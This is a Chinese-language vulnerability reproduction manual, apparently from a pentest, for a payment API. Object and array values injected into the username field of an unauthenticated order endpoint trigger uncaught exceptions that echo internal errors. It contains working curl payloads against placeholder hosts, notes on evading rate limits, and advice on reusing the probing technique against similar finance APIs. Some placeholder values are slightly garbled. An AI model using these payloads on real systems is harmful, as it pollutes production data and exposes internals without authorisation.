# 未捕获异常 + 内部错误回显（username 类型注入）—— 复现手册

## 0. 归类与定位
- 漏洞性质：可用性/健壮性缺陷 + 内部实现泄露（错误消息回显）。服务端把订单 `username`
 直接当字符串调用 `String.prototype.toLowerCase`，无类型校验。
- 前置条件：目标为「自研 Express 风格 JSON API + QRIS 收单模块」的资金/会员站；
 `POST /api/payment/qris/create` **无需任何凭证**，且 `username` 原样落库。
- 影响：任何匿名者可低成本批量制造「畸形订单」（userId=GUEST 的污染单），
 并在查询时稳定触发 500 级未捕获异常 → 日志噪声 + 内部代码细节泄露。
 **不构成入账、不算越权读取、不产生资金变动**，故定 low/信息级。

## 1. 判据（三条同时成立才算）
1. 匿名 POST create，`username` 传对象/数组，响应 `200 {"success":true,...}` 且
 `transaction.username` 原样回显该非字符串结构（证明无类型校验、原样落库）。
2. 拿 `target128.example.com` 查 status，响应 `{"success":false,"error":"tx.username.toLowerCase is not a function"}`。
3. 阳性对照：正常字符串 username 的订单查 status 返回 `{"success":true,"status":"pending","paid":false,...}`
 —— 证明异常由 username 类型引起，而不是接口本身挂了。

## 2. 请求/命令
```bash
TARGET=https://.target135.example.com
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/203.0.113.145 Safari/537.36'

# ① 匿名建单，username 为非字符串（对象）
curl -sS --noproxy '*' -A "$UA" -X POST "$TARGET/api/payment/qris/create" \
 -H 'Content-Type: application/json' \
 -d '{"amount":10000,"username":{"$ne":null}}'
# → 200 {"success":true,"transaction":{"id":"DEP-532410","userId":"GUEST","username":{"$ne":null},...}}

# ② 按 txId 查状态 → 触发未捕获异常
curl -sS --noproxy '*' -A "$UA" "$TARGET/api/payment/qris/status/DEP-532410"
# → {"success":false,"error":"tx.username.toLowerCase is not a function"}

# ③ 数组型复测（确认不是单个 payload 的偶然）
curl -sS --noproxy '*' -A "$UA" -X POST "$TARGET/api/payment/qris/create" \
 -H 'Content-Type: application/json' -d '{"amount":10000,"username":["xr4341zz9"]}'
# → id = DEP-538352，查 status 同错误
```
间隔 ≥5s 单发，避免被风控限速或给目标造成无谓日志堆积。

## 3. 失败时的常见原因
- create 返回 401/403：该实例的 create 挂了鉴权（与本站不同，说明不是同一实现路径），
 先确认 `POST /api/payment/qris/create` 是否真匿名。
- status 返回正常 pending 而不是报错：说明服务器对 username 做了类型强转/校验
 （如 `String(tx.username)`），此手法不成立。
- status 返回 404/找不到单：create 实际没落库（静默建单），先验证 create 的返回 id 能否被 status 认。
- 错误信息被统一异常处理器吞掉（只回 `{"success":false}` 无 error 字段）：仍有可用性影响，
 但内部实现泄露这条判不成立，降级记录。
- `username` 服务端被 normalize 成字符串再存：对象会被转成 `[object Object]`，则 status 不报错。

## 4. 与既有同目标结论的关
本目标同域还验证过：匿名建单 + 匿名 status 读余额（越权/信息泄露）、admin 前端泄露。
本条是**独立角度**——「类型校验缺失导致的未捕获异常与内部错误回显」，不是越权读取，
也不是入账，故单独成条、单独定 low。后续打同类自研资金 API 时，可把「create 无鉴权」
当作放大器：任何 create 可写入的字段都值得做一次类型矩阵探测（string→object/array/number/null），
用 status/detail 回显去逼出内部类型错误——常能据此判断服务端语言栈与实现细节。
